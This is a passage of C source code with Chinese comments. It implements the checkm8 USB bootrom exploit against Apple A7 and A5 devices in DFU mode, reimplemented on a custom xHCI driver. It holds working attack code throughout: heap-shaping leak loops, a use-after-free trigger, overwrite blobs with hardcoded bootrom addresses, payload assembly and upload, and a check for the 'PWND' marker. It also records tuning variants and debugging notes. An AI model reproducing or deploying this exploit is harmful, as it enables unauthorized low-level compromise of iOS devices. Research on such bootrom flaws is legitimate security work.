        printf("[4/6] 跳过 stall\n");
    } else {
        do_ctrl_out(0x02, 3, 0, 0x80, 0, NULL, &cc);
        printf("[4/6] stall(一次) cc=%lu\n", cc);
    }

    /* ---- 6. 泄漏循环 ---- */
    printf("[5/6] leak × %d\n", leak);
    ok = 0;
    for (i = 0; i < leak; i++) {
        cc = 0;
        ZeroMemory(lb, sizeof(lb));
        do_ctrl(0x80, 6, 0x0304, 0x040A, 0x40, lb, &cc);
        if (i == 0) printf("  第一次 leak cc=%lu 前4字节=%02X %02X %02X %02X\n",
                           cc, lb[0], lb[1], lb[2], lb[3]);
        if (cc == 1) ok++;
        if ((i % 250) == 249) printf("  %d 次，成功 %d\n", i + 1, ok);
        if (cc != 1 && i > 20) { printf("  第 %d 次开始失败，停\n", i); break; }
    }
    printf("  leak 完成：%d/%d 成功\n", ok, leak);
    if (ok < 20) { printf("  设备没在配合，退出\n"); return 4; }

    /* ---- 7. 组 payload（和 gaster 同一份布局）---- */
    body    = g_a7_notA9_sz;                  /* 104 */
    hsz     = g_a7_handler_struct_sz;         /* 56 */
    psz     = (int)sizeof(g_a7_payload_notA9) - body;
    hbodysz = (int)sizeof(g_a7_handler) - hsz;
    off = 0;
    memcpy(data + off, g_a7_payload_notA9, psz); off += psz;

    p = data + off;
    memcpy(p, " PWND:[checkm8]", 15);
    a7_put64(p + 16, 0x1800E1000ULL - hbodysz - hsz);
    a7_put64(p + 24, 0x180086CA0ULL);
    a7_put64(p + 32, 0x180086C70ULL);
    a7_put64(p + 40, (unsigned long long)(psz + body));
    a7_put64(p + 48, (unsigned long long)(hbodysz + hsz));
    a7_put64(p + 56, 0x10000ED50ULL);
    a7_put64(p + 64, 0x180086CDCULL);
    a7_put64(p + 72, 0x10000BFECULL);
    a7_put64(p + 80, 0x180080562ULL);
    a7_put64(p + 88, 0x100005CE0ULL);
    off += body;

    memcpy(data + off, g_a7_handler, hbodysz); off += hbodysz;
    p = data + off;
    a7_put64(p + 0,  0x10000CFB4ULL);
    a7_put64(p + 8,  0x180380000ULL);
    a7_put64(p + 16, 0x6578656365786563ULL);
    a7_put64(p + 24, 0x646F6E65646F6E65ULL);
    a7_put64(p + 32, 0x6D656D636D656D63ULL);
    a7_put64(p + 40, 0x10000ED50ULL);
    a7_put64(p + 48, 0x10000CC78ULL);
    off += hsz;

    /* ---- 8. overwrite：00/00 + 0x30 字节 ---- */
    ZeroMemory(ow, sizeof(ow));
    a7_put64(ow + 0x20, 0x180380000ULL);
    cc = 0;
    do_ctrl_out(0x00, 0x00, 0, 0, 0x30, ow, &cc);
    printf("[6/6] overwrite(00/00) cc=%lu\n", cc);
    /* 写进去了没有？再问一次状态：还能答说明写可能没落到活对象上 */
    printf("  overwrite 后状态探针 cc=%d\n", a7_dfu_state());

    /* ---- 9. 传 payload ---- */
    cc = 0;
    do_ctrl_out(0x21, 1, 0, 0, off, data, &cc);
    printf("  payload %d 字节 cc=%lu\n", off, cc);

    if (!getenv("A7C_NOCOMMIT")) {
        /* 按 DFU 的规矩把这次下载"提交"：16 字节后缀 + 零长度 + 三次状态 */
        do_ctrl_out(0x21, 1, 0, 0, 16, zeros, &cc);
        printf("  suffix cc=%lu\n", cc);
        do_ctrl_out(0x21, 1, 0, 0, 0, NULL, &cc);
        printf("  零长度 cc=%lu\n", cc);
        printf("  manifest: %d %d %d\n", a7_dfu_state(), a7_dfu_state(), a7_dfu_state());
    }

    Sleep(150);
    tlog_mark("reset"); ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(400);
    ZeroMemory(ser, sizeof(ser));
    read_serial(ser, sizeof(ser));
    printf("  之后串号: %s\n", ser[0] ? ser : "(读不到)");
    if (strstr(ser, "PWND:[")) { printf("  OK: pwned\n"); return 0; }
    return 7;
}

/* ============ A7 / checkra1n 完整流程（照 iPwnder32 get_exploit_configuration 参数）============
   A7(0x8960): large_leak=7936, hole=0, overwrite_offset=0x580, overwrite_len=0x30
   两阶段：
     阶段A 塑形：02/03 一次 → 500ms → 7936×leak(0x40) → no_leak(0x41) → 复位
     阶段B 利用：async UaF → CLR_STATUS → 500ms → 复位 → 02/03 一次 → 1×leak
                 → overwrite(0x5B0, blob@0x580) → payload → 复位 → 检查
   注意：iPwnder32 是 GPL-3.0，这里只借鉴参数与流程，代码为本项目自写。 */

#define A7_LEAK_N      7936
#define A7_OW_OFF      0x580
#define A7_OW_LEN      0x30

static int a7x_pwn2(unsigned long port, int truncUs, int leakN);

static int a7x_pwn(unsigned long port)
{
    return a7x_pwn2(port, 100, A7_LEAK_N);
}

static int a7x_pwn2(unsigned long port, int truncUs, int leakN)
{
    int leakDelayUs = 0;
    unsigned long die[2], cc = 0, sent = 0;
    static unsigned char zeros[0x800];
    static unsigned char owbuf[A7_OW_OFF + A7_OW_LEN + 0x10];
    static unsigned char data[0x900];
    unsigned char lb[0x40];
    char ser[256];
    int i, ok, off, body, hsz, psz, hbodysz;
    unsigned char *p;

    ZeroMemory(zeros, sizeof(zeros));
    ZeroMemory(owbuf, sizeof(owbuf));
    ZeroMemory(data, sizeof(data));
    die[0] = port; die[1] = 0x103;

    tlog_mark("reset"); ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(300);
    /* 上一轮失败会停在 5（DNLOAD-IDLE）：零长度收尾 → 复位，回到干净的 2 */
    {
        int st = a7_dfu_state(), k;
        if (st == 5) {
            do_ctrl_out(0x21, 1, 0, 0, 0, NULL, &cc);
            Sleep(200);
            for (k = 0; k < 5; k++) { st = a7_dfu_state(); if (st == 8) break; Sleep(100); }
            tlog_mark("reset"); ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
            Sleep(350);
        }
    }
    read_serial(ser, sizeof(ser));
    printf("  dev: %s\n", ser);
    if (!strstr(ser, "CPID:8960")) { printf("  不是 A7\n"); return 1; }
    if (strstr(ser, "PWND:["))     { printf("  已经 pwned\n"); return 0; }

    tlog_open();
    tlog_mark("start");

    /* A5X_BARE=1：裸模式（BSR=1），设备不出地址，和 Arduino 的 addr=0 一致。
       这种模式插槽停在 Default，STALL 之后只能用 rebuild 救，不能用 Reset EP。 */
    if (getenv("A5X_BARE")) {
        unsigned long v = 1;
        int r = ioctl(IMAG_XHCI_SETBSR, &v, sizeof(v), NULL, 0, NULL);
        printf("  BSR=1（裸模式）rc=%d\n", r);
    }

    /* 预检：干净设备进 DFU 后一定停在 2(idle)。不是 2 就别跑了 ——
       上一次失败会把状态机留在 5/7/8 甚至读不出来，跑出来的数据全是废的。 */
    {
        int st0 = a7_dfu_state();
        printf("  起始状态=%d %s\n", st0, st0 == 2 ? "(干净)" : "(不干净！)");
        if (st0 != 2) {
            printf("  ✗ 设备状态不干净，请重新进 DFU 再跑（本轮直接退出，不消耗设备）\n");
            return 5;
        }
    }

    /* 自愈：上一次失败会把设备停在 5(DNLOAD-IDLE) 或 7(MANIFEST)，
       这时能读到串号，但 DFU 状态机是脏的 —— 必须先弄回 2(idle) 再开工。 */
    {
        int st = a7_dfu_state(), k;
        if (st == 5 || st == 7) {
            do_ctrl_out(0x21, 1, 0, 0, 0, NULL, &cc);      /* 零长度收尾 */
            Sleep(200);
            for (k = 0; k < 6; k++) { st = a7_dfu_state(); if (st == 8 || st == 2) break; Sleep(100); }
            ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
            Sleep(400);
            printf("  自愈后状态=%d\n", a7_dfu_state());
        }
    }

    /* ================= 阶段 A：堆塑形 ================= */
    tlog_mark("A1");
    printf("[A1] 复位完成，发 02/03\n");
    if (!getenv("A7X_NOSTALL")) do_ctrl_out(0x02, 3, 0, 0x80, 0, NULL, &cc);
    printf("     cc=%lu，立刻复位（模拟 macOS 的 ClearPipeStall）\n", cc);
    tlog_mark("reset"); ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(400);
    printf("     复位后状态=%d，再等 500ms\n", a7_dfu_state());
    Sleep(500);

    tlog_mark("A2");
    {
        const char *e = getenv("A7X_LEAK_US");
        leakDelayUs = e ? atoi(e) : 0;
        printf("[A2] leak × %d（间隔 %dµs）\n", leakN, leakDelayUs);
    }
    ok = 0;
    for (i = 0; i < leakN; i++) {
        cc = 0;
        ZeroMemory(lb, sizeof(lb));
        do_ctrl(0x80, 6, 0x0304, 0x040A, 0x40, lb, &cc);
        if (i == 0) printf("     第1次 cc=%lu 数据=%02X %02X %02X %02X\n", cc, lb[0], lb[1], lb[2], lb[3]);
        if (cc == 1) ok++;
        {
            const char *e = getenv("A7X_LEAK_US");
            int us = e ? atoi(e) : 0;
            if (us > 0) { udelay(us); leakDelayUs = us; }
        }
        if ((i % 2000) == 1999) printf("     %d 次\n", i + 1);
        if (cc != 1 && i > 5) { printf("     第 %d 次失败(cc=%lu)，停\n", i, cc); break; }
    }
    printf("     成功 %d/%d\n", ok, leakN);
    if (ok < leakN) return 4;

    tlog_mark("A3");
    printf("[A3] no_leak(0x41)\n");
    ZeroMemory(lb, sizeof(lb));
    do_ctrl(0x80, 6, 0x0304, 0x040A, 0x41, lb, &cc);
    printf("     cc=%lu\n", cc);

    /* ================= 阶段 B：利用 ================= */
    tlog_mark("B1");
    printf("[B1] 复位重连\n");
    tlog_mark("reset"); ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(400);

    tlog_mark("B2");
    printf("[B2] UaF 触发（0x800, %dµs）\n", truncUs);
    g_asyncDataLen = 0x800;
    cc = async_ctrl(0x21, 1, 0, 0, 0x800, zeros, truncUs, &sent);
    g_asyncDataLen = 0;
    printf("     cc=%lu sent=0x%lX\n", cc, sent);

    if (getenv("A7X_CLR2")) {
        /* 变体：先复位把 EP0 救活，再发 CLR_STATUS —— 否则它 31ms 超时，从没真正生效过 */
        tlog_mark("B4");
        printf("[B4] 先复位\n");
        tlog_mark("reset"); ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
        Sleep(400);
        do_ctrl_out(0x21, 4, 0, 0, 0, NULL, &cc);
        tlog_mark("B3");
        printf("[B3] CLR_STATUS(复位后) cc=%lu\n", cc);
        Sleep(500);
    } else {
        do_ctrl_out(0x21, 4, 0, 0, 0, NULL, &cc);
        tlog_mark("B3");
        printf("[B3] CLR_STATUS cc=%lu\n", cc);
        Sleep(500);

        tlog_mark("B4");
        printf("[B4] 复位重连\n");
        tlog_mark("reset"); ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
        Sleep(400);
    }

    if (!getenv("A7X_NOSTALL")) do_ctrl_out(0x02, 3, 0, 0x80, 0, NULL, &cc);
    tlog_mark("B5");
    printf("[B5] 02/03 cc=%lu，立刻复位\n", cc);
    tlog_mark("reset"); ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(400);
    printf("     复位后状态=%d\n", a7_dfu_state());

    ZeroMemory(lb, sizeof(lb));
    do_ctrl(0x80, 6, 0x0304, 0x040A, 0x40, lb, &cc);
    tlog_mark("B6");
    printf("[B6] leak×1 cc=%lu\n", cc);

    /* ---------- overwrite：0x5B0 总长，blob 放在 0x580 ---------- */
    a7_put64(owbuf + A7_OW_OFF + 0x20, 0x180380000ULL);
    tlog_mark("B7");
    printf("[B7] overwrite %d 字节（blob@0x%X）\n", A7_OW_OFF + A7_OW_LEN, A7_OW_OFF);
    cc = 0;
    do_ctrl_out(0x00, 0x00, 0, 0, A7_OW_OFF + A7_OW_LEN, owbuf, &cc);
    printf("     cc=%lu\n", cc);
    printf("     之后状态=%d\n", a7_dfu_state());

    /* ---------- 验证：overwrite 到底有没有落进设备堆 ----------
       泄漏请求会把设备侧缓冲区的内容回读给我们。如果那 0x30 字节真的写进了堆，
       后面某次分配复用同一块内存时，泄漏里就会出现 0x180380000 这个魔数。 */
    if (getenv("A7X_SCAN")) {
        static const unsigned char magic[8] = {0x00,0x00,0x80,0x38,0x01,0x00,0x00,0x00};
        int n, k, hit = 0;
        printf("[SCAN] overwrite 后扫 200 次泄漏里的魔数\n");
        for (n = 0; n < 200; n++) {
            ZeroMemory(lb, sizeof(lb));
            cc = 0;
            do_ctrl(0x80, 6, 0x0304, 0x040A, 0x40, lb, &cc);
            if (cc != 1) continue;
            for (k = 0; k + 8 <= 0x40; k++) {
                if (memcmp(lb + k, magic, 8) == 0) {
                    printf("  第 %d 次泄漏，偏移 0x%X 命中魔数！前16字节:", n, k);
                    for (k = 0; k < 16; k++) printf(" %02X", lb[k]);
                    printf("\n");
                    hit = 1;
                    break;
                }
            }
            if (hit) break;
        }
        if (!hit) printf("  200 次都没读到魔数（写入可能落在别的对象上）\n");
    }

    /* ---------- payload（checkra1n 版，928 字节，带 14 处地址补丁和两段跳板）---------- */
    memcpy(data, g_a7c_payload, sizeof(g_a7c_payload));
    off = (int)sizeof(g_a7c_payload);

    cc = 0;
    do_ctrl_out(0x21, 1, 0, 0, off, data, &cc);
    tlog_mark("B8");
    printf("[B8] payload %d 字节 cc=%lu\n", off, cc);

    Sleep(150);
    tlog_mark("reset"); ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(500);
    ZeroMemory(ser, sizeof(ser));
    read_serial(ser, sizeof(ser));
    printf("  之后串号: %s\n", ser[0] ? ser : "(读不到)");
    if (strstr(ser, "PWND:[")) { printf("  >>> OK: pwned <<<\n"); return 0; }
    return 7;
}

/* ============ A7 / checkra1n 严格流程（不看返回值，不放复位）============
   关键认识：SET_FEATURE(HALT) 之后 EP0-IN 被锁，设备仍然会处理 SETUP 并分配缓冲区，
   只是回不了数据，我们这边看到的是超时。参考实现从不检查返回值，
   所以这里也全部忽略 —— 一堆"失败"的请求其实都完成了它们的堆操作。 */

static int a7x2_pwn(unsigned long port)
{
    unsigned long die[2], cc = 0, sent = 0;
    static unsigned char zeros[0x800];
    static unsigned char owbuf[A7_OW_OFF + A7_OW_LEN + 0x10];
    static unsigned char data[0xA00];
    unsigned char lb[0x40];
    char ser[256];
    int i, ok, off;
    DWORD t0;

    ZeroMemory(zeros, sizeof(zeros));
    ZeroMemory(owbuf, sizeof(owbuf));
    ZeroMemory(data, sizeof(data));
    die[0] = port; die[1] = 0x103;

    tlog_mark("reset"); ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(300);
    read_serial(ser, sizeof(ser));
    printf("  dev: %s\n", ser);
    if (!strstr(ser, "CPID:8960")) { printf("  不是 A7\n"); return 1; }
    if (strstr(ser, "PWND:["))     { printf("  已经 pwned\n"); return 0; }

    /* ---------- 阶段 A：塑形（全部忽略返回值）---------- */
    printf("[A] 02/03 → 500ms → 7936 leak → no_leak\n");
    do_ctrl_out(0x02, 3, 0, 0x80, 0, NULL, &cc);
    printf("    02/03 cc=%lu\n", cc);
    Sleep(500);

    ok = 0; t0 = GetTickCount();
    g_ctrl_to = 2;                 /* 参考实现用 1ms：超时是常态，别等 1.5 秒 */
    for (i = 0; i < A7_LEAK_N; i++) {
        cc = 0;
        ZeroMemory(lb, sizeof(lb));
        do_ctrl(0x80, 6, 0x0304, 0x040A, 0x40, lb, &cc);
        if (cc == 1) ok++;
        if ((i % 2000) == 1999)
            printf("    %d 次（成功 %d，耗时 %lu ms）\n", i + 1, ok, GetTickCount() - t0);
    }
    printf("    完成：成功 %d/%d\n", ok, A7_LEAK_N);

    ZeroMemory(lb, sizeof(lb));
    do_ctrl(0x80, 6, 0x0304, 0x040A, 0x41, lb, &cc);
    printf("    no_leak cc=%lu\n", cc);
    g_ctrl_to = 1500;

    /* ---------- 复位（参考实现有这一步）---------- */
    printf("[B] 复位 → UaF\n");
    tlog_mark("reset"); ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(400);

    g_asyncDataLen = 0x800;
    cc = async_ctrl(0x21, 1, 0, 0, 0x800, zeros, 100, &sent);
    g_asyncDataLen = 0;
    printf("    UaF cc=%lu sent=0x%lX\n", cc, sent);

    if (getenv("A7X_CLR2")) {
        /* 变体：先复位把 EP0 救活，再发 CLR_STATUS（否则它 31ms 超时，从没生效过） */
        tlog_mark("reset"); ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
        Sleep(400);
        do_ctrl_out(0x21, 4, 0, 0, 0, NULL, &cc);
        printf("    CLR_STATUS(复位后) cc=%lu\n", cc);
        Sleep(500);
    } else {
        do_ctrl_out(0x21, 4, 0, 0, 0, NULL, &cc);
        printf("    CLR_STATUS cc=%lu\n", cc);
        Sleep(500);

        /* ---------- 又一次复位（参考实现有）---------- */
        tlog_mark("reset"); ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
        Sleep(400);
    }

    /* ---------- 收尾：02/03 → 1 次 leak → overwrite → payload ---------- */
    printf("[C] 02/03 → leak×1 → overwrite → payload\n");
    do_ctrl_out(0x02, 3, 0, 0x80, 0, NULL, &cc);
    printf("    02/03 cc=%lu\n", cc);

    ZeroMemory(lb, sizeof(lb));
    do_ctrl(0x80, 6, 0x0304, 0x040A, 0x40, lb, &cc);
    printf("    leak×1 cc=%lu\n", cc);

    a7_put64(owbuf + A7_OW_OFF + 0x20, 0x180380000ULL);
    cc = 0;
    do_ctrl_out(0x00, 0x00, 0, 0, A7_OW_OFF + A7_OW_LEN, owbuf, &cc);
    printf("    overwrite cc=%lu\n", cc);

    memcpy(data, g_a7c_payload, sizeof(g_a7c_payload));
    off = (int)sizeof(g_a7c_payload);
    cc = 0;
    do_ctrl_out(0x21, 1, 0, 0, off, data, &cc);
    printf("    payload %d 字节 cc=%lu\n", off, cc);

    /* ---------- 收尾 ---------- */
    Sleep(150);
    tlog_mark("reset"); ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(500);
    ZeroMemory(ser, sizeof(ser));
    read_serial(ser, sizeof(ser));
    printf("  之后串号: %s\n", ser[0] ? ser : "(读不到)");
    if (strstr(ser, "PWND:[")) { printf("  >>> OK: pwned <<<\n"); return 0; }
    return 7;
}

/* ================= A5：checkm8-a5 一比一复刻 =================
   依据：docs/PwnA5/ref/checkm8-a5/checkm8-a5.ino + 实机 trace
   三个阶段（与源码逐行对应）：

   阶段1 heap_feng_shui
       02/03(wIndex=0x80) 一次 → 620 次 GET_DESCRIPTOR(0x80) → no_leak(0x81)
   阶段2 set_global_state
       21/01 wLen=0x40 发 2 包 → ZLP → GET_STATUS ×2 → 21/01 wLen=0x700 发 28 包
   阶段3 heap_occupation
       no_leak(0x81) → 00/00 wLen=0x40（0xCC 垫包 + overwrite）→
       21/01 wLen=640（0xCC 垫包 + 640 字节 payload）

   注意：参考实现里**没有**"0x800 传一半掐断"这一步。 */

/* ============ A5：ipwndfu 原生流程（嫁接版） ============
   为什么另起一条：
     checkm8-a5（Arduino）那套要求"发满数据但不发 status 阶段"，
     xHCI 的 TD 必须完整（SETUP+DATA+STATUS），做不到。
     而 ipwndfu 的流程用"提交后立刻取消"（async + 短窗口），正是 xHCI 能表达的。

   分工：
     结构借 ipwndfu —— 阶段之间 USB reset、0x800 用 100µs 取消、DFU_CLRSTATUS、最后 reset 触发
     参数用 checkm8-a5（A5 上真正验证过）—— 620 次 leak / wLength 0x80 / padding 0x640 / 64B overwrite

   注：ipwndfu 的 A5 配置历史上没成功过，但它的 overwrite 是借 8947 的 0x660（注释写 unknown），
       跟 A5 实际的 128 字节堆块不匹配。这里换成 checkm8-a5 的 64 字节版本。 */
static int a5x_ipwndfu(unsigned long port)
{
    unsigned long die[2], cc = 0, sent = 0;
    unsigned char buf[0x100];
    static unsigned char data[0x800];
    char ser[256];
    int i;
    const unsigned char *payload = g_a5_payload_8942;
    int padding = g_a5_padding_8942;
    unsigned long leaks = getenv("A5X_LEAKS") ? strtoul(getenv("A5X_LEAKS"), NULL, 10) : 620;
    unsigned long leakwin = getenv("A5X_LEAK_WIN") ? strtoul(getenv("A5X_LEAK_WIN"), NULL, 10) : 12000;

    memset(data, 0, sizeof(data));
    die[0] = port; die[1] = 0x103;

    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(300);
    read_serial(ser, sizeof(ser));
    printf("  dev: %s\n", ser[0] ? ser : "(读不到)");
    if (!strstr(ser, "CPID:8942")) { printf("  不是 8942，停手\n"); return 1; }
    if (strstr(ser, "PWND:["))     { printf("  已经 pwned\n"); return 0; }
    printf("  padding=0x%X  leaks=%lu  窗口=%luµs\n", padding, leaks, leakwin);

    /* ---- 阶段 1：堆风水 ---- */
    printf("[1/4] stall + %lu 次 leak + no_leak\n", leaks);
    do_ctrl_out(0x02, 3, 0, 0x80, 0, NULL, &cc);
    printf("  stall cc=%lu\n", cc);

    /* stall 之后必须端口复位，把设备拉回干净状态再泄漏 ——
       这是 A5X_RESET_AFTER_STALL 的行为，漏掉它 no_leak 就会 0xFFFF0020。 */
    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(300);
    printf("  复位后状态=%d\n", a7_dfu_state());

    for (i = 0; i < (int)leaks; i++) {
        sent = 0;
        /* 泄漏必须用"SETUP 后等 12ms 再推 IN"这个原语（g_asyncSetupDelay），
           跟朋友 trace 里 12ms 的包间距对应；直接把 SETUP+DATA 一起发、
           12ms 后再 Stop，是另一种语义，实测会让 no_leak 收尾失败。 */
        g_asyncSetupDelay = leakwin;
        async_ctrl(0x80, 6, 0x0304, 0x040A, 0x80, NULL, 1500, &sent);
        g_asyncSetupDelay = 0;
        if ((i % 200) == 199) printf("  %d/%lu\n", i + 1, leaks);
    }
    ZeroMemory(buf, sizeof(buf));
    do_ctrl(0x80, 6, 0x0304, 0x040A, 0x81, buf, &cc);
    printf("  no_leak cc=%lu\n", cc);

    /* ---- USB reset（ipwndfu 在每个阶段之间都做）---- */
    printf("  USB reset\n");
    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(500);
    read_serial(ser, sizeof(ser));
    printf("  reset 后: %s\n", ser[0] ? ser : "(读不到)");
    /* reset 之后先用一笔小传输探一下 EP0 环：能通说明环正常，
       后面 0x800 若还 cc=27，那就是长度/结构问题而不是环问题。 */
    ZeroMemory(buf, sizeof(buf));
    do_ctrl(0xA1, 3, 0, 0, 6, buf, &cc);
    printf("  探测 GET_STATUS cc=%lu 状态=%u\n", cc, buf[4]);

    /* 长度阶梯：async 路径在不同长度下的表现。
       小包（6B）走同步路径一直是通的，大包（1664B）走异步一直 cc=27。
       这里用同一套 async 原语扫长度，找出"从多大开始失败"——
       若 8/64 也失败，是 EP0 配置（MPS）问题；
       若小长度通过、大长度失败，是 TD 长度/缓冲问题。 */
    if (getenv("A5X_PROBE_LEN")) {
        static const int lens[] = { 8, 16, 32, 64, 128, 256, 512 };
        int li;
        for (li = 0; li < (int)(sizeof(lens) / sizeof(lens[0])); li++) {
            unsigned long s9 = 0;
            cc = async_ctrl(0x80, 6, 0x0304, 0x040A, (USHORT)lens[li], NULL, 2000, &s9);
            printf("      [probe] GET_DESC wLen=%d cc=%lu sent=0x%lX\n", lens[li], cc, s9);
        }
    }

    /* 预热：端口复位后第一条 async 传输必然 cc=27 —— 环刚被重建，
       控制器还没把出队指针走起来。用一条无关紧要的 GET_DESC 把它吃掉，
       否则第一条真正要发的大包会被这条规律误伤（run-24~32 全部栽在这）。 */
    {
        unsigned long sw = 0;
        async_ctrl(0x80, 6, 0x0304, 0x040A, 16, NULL, 2000, &sw);
    }

    /* ---- 阶段 2：0x800 发一点就取消 + CLRSTATUS ---- */
    printf("[2/4] setup: 0x800 短窗口取消 + DFU_CLRSTATUS\n");
    memset(data, 'A', sizeof(data));
    {
        /* 长度：ipwndfu 原版用 0x800（2048），但 A5 上实测 cc=27/sent=0 发不出去；
           run-18 里 0x680(1664) 是能发的，所以这里用 A5 自己的 padding+0x40。 */
        unsigned long s2 = getenv("A5X_S2_WIN") ? strtoul(getenv("A5X_S2_WIN"), NULL, 10) : 12000;
        int s2len = getenv("A5X_S2_LEN") ? atoi(getenv("A5X_S2_LEN")) : padding + 0x40;
        cc = async_ctrl(0x21, 1, 0, 0, s2len, data, s2, &sent);
        printf("  async wLen=0x%X cc=%lu sent=0x%lX（窗口 %luµs）\n", s2len, cc, sent, s2);
    }

    /* 大包之后、CLRSTATUS 之前读一次真实状态：
       cc=1 说明含 STATUS 的整条 TD 成功完成，设备多半已经把这笔下载正常收尾、
       推进到下一个 DFU 状态。参考实现不发 STATUS，设备停在中途 —— 两者的差别就
       体现这个值上。 */
    ZeroMemory(buf, sizeof(buf));
    do_ctrl(0xA1, 3, 0, 0, 6, buf, &cc);
    printf("  大包后状态=%u cc=%lu\n", buf[4], cc);
    /* DFU_CLRSTATUS 只在设备处于 ERROR 状态时合法。
       我们的流程走到这里设备是状态 5（DNLOAD-IDLE，正常下载中），
       此时发 CLRSTATUS 属于非法请求，很可能就是后面一连串 cc=4 的起因。
       ipwndfu 之所以在这里发，是因为它的大包只跑了 100µs 就取消，设备停在别处。
       A5X_NO_CLR=1 可以跳过它对比。 */
    if (!getenv("A5X_NO_CLR")) {
        do_ctrl_out(0x21, 4, 0, 0, 0, NULL, &cc);
        printf("  clr_status cc=%lu\n", cc);
    } else {
        printf("  跳过 clr_status\n");
    }
    Sleep(500);

    /* ---- 阶段 3：堆占位 ---- */
    printf("[3/4] stall + leak + overwrite + payload\n");
    /* A5 的原始流程阶段 3 没有 stall（那是 ipwndfu 的 A6 路径）。
       02/03 会让 EP0 进 halt，后面所有请求都会超时 —— 实测 stall cc=6 之后
       紧接着 leak/overwrite/payload 全是 0xFFFF0020。 */
    if (!getenv("A5X_NO_STALL")) {
        do_ctrl_out(0x02, 3, 0, 0x80, 0, NULL, &cc);
        printf("  stall cc=%lu\n", cc);
    } else {
        printf("  跳过 stall\n");
    }
    ZeroMemory(buf, sizeof(buf));
    /* A5 阶段 3 用的是 no_leak（wLength=0x81），不是 leak（0x80）。 */
    do_ctrl(0x80, 6, 0x0304, 0x040A, 0x81, buf, &cc);
    printf("  no_leak cc=%lu\n", cc);

    if (getenv("A5X_SUBMIT3")) {
        /* checkm8 收尾三连：只提交、不等完成、不 Stop。
           上一笔留在环上不结束，下一笔的 SETUP 到达时把它顶掉 —— 这才是
           参考实现（AVR）的行为，设备侧被中断的 DFU 任务结构才会被改坏。 */
        busy_us(350);
        printf("  submit_leak(0x81)  cc=%lu\n", submit_ctrl(0x80, 6, 0x0304, 0x040A, 0x81, NULL, 0));

        /* overwrite：0xCC 垫包 + 64B overwrite = 实际 128 > wLength 64 */
        memset(data, 0xCC, 0x40);
        memcpy(data + 0x40, g_a5_overwrite, 0x40);
        busy_us(280);
        printf("  submit_overwrite(128/64) cc=%lu\n", submit_ctrl(0x00, 0x00, 0, 0, 0x40, data, 0x80));

        /* payload：0xCC 垫包 + 640B = 实际 704 > wLength 640 */
        memset(data, 0xCC, 0x40);
        memcpy(data + 0x40, payload, 640);
        busy_us(600);
        printf("  submit_payload(704/640)  cc=%lu\n", submit_ctrl(0x21, 1, 0, 0, 640, data, 704));
    } else {
    {
        unsigned long s3 = 0, w3 = getenv("A5X_S3_WIN") ? strtoul(getenv("A5X_S3_WIN"), NULL, 10) : 5000;
        int nopad = getenv("A5X_NO_PAD") != NULL;

        if (nopad) {
            /* A6 风格：wLength 与数据等长，完全合法，靠 UAF 而非溢出。
               leak 释放掉的块由这一笔正好填进去。 */
            g_asyncDataLen = 0;
            g_asyncSetupDelay = 400;
            cc = async_ctrl(0x00, 0x00, 0, 0, 0x40, g_a5_overwrite, w3, &s3);
            g_asyncSetupDelay = 0;
            printf("  overwrite(64/64) sent=%lu cc=%lu\n", s3, cc);

            g_asyncSetupDelay = 1300;
            cc = async_ctrl(0x21, 1, 0, 0, 640, payload, w3, &s3);
            g_asyncSetupDelay = 0;
            printf("  payload(640/640) sent=%lu cc=%lu\n", s3, cc);
        } else {

        /* overwrite：0x40 的 0xCC 垫包 + 64 字节 overwrite，实际发 128 > wLength=64 —— 溢出点 */
        memset(data, 0xCC, 0x40);
        memcpy(data + 0x40, g_a5_overwrite, 0x40);
        g_asyncDataLen = 0x80;
        g_asyncSetupDelay = 400;
        cc = async_ctrl(0x00, 0x00, 0, 0, 0x40, data, w3, &s3);
        g_asyncDataLen = 0;
        g_asyncSetupDelay = 0;
        printf("  overwrite(128B/64) sent=%lu cc=%lu\n", s3, cc);

        /* payload：0x40 垫包 + 640 字节 payload，wLength=640 */
        memset(data, 0xCC, 0x40);
        memcpy(data + 0x40, payload, 640);
        g_asyncDataLen = 704;
        g_asyncSetupDelay = 1300;
        cc = async_ctrl(0x21, 1, 0, 0, 640, data, w3, &s3);
        g_asyncDataLen = 0;
        g_asyncSetupDelay = 0;
        printf("  payload(704B/640) sent=%lu cc=%lu\n", s3, cc);
    }
    }
    }

    /* ---- USB reset 触发执行 ---- */
    printf("[4/4] USB reset 触发\n");
    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(700);
    read_serial(ser, sizeof(ser));
    printf("  串号: %s\n", ser[0] ? ser : "(读不到)");
    if (strstr(ser, "PWND:[")) { printf("  >>> OK: pwned <<<\n"); return 0; }
    return 7;
}

/* a5s2 <port>：阶段 2 逐步探测。
   目的：区分“阶段 1 + 复位后设备还能不能正常跑 21/01 DNLOAD”与“只有超过
   wLength 的第二包卡住”。每步打印 cc / resid / GET_STATUS 读到的 DFU 状态。 */
static int a5s2_probe(unsigned long port)
{
    unsigned long die[2], cc = 0;
    unsigned char buf[0x100], data[0x800];
    int i;
    die[0] = (ULONG)port; die[1] = 0x103;

    printf("state0=%d\n", a7_dfu_state());

    /* 阶段 1：stall + 620 次 leak（与 a5x 相同） */
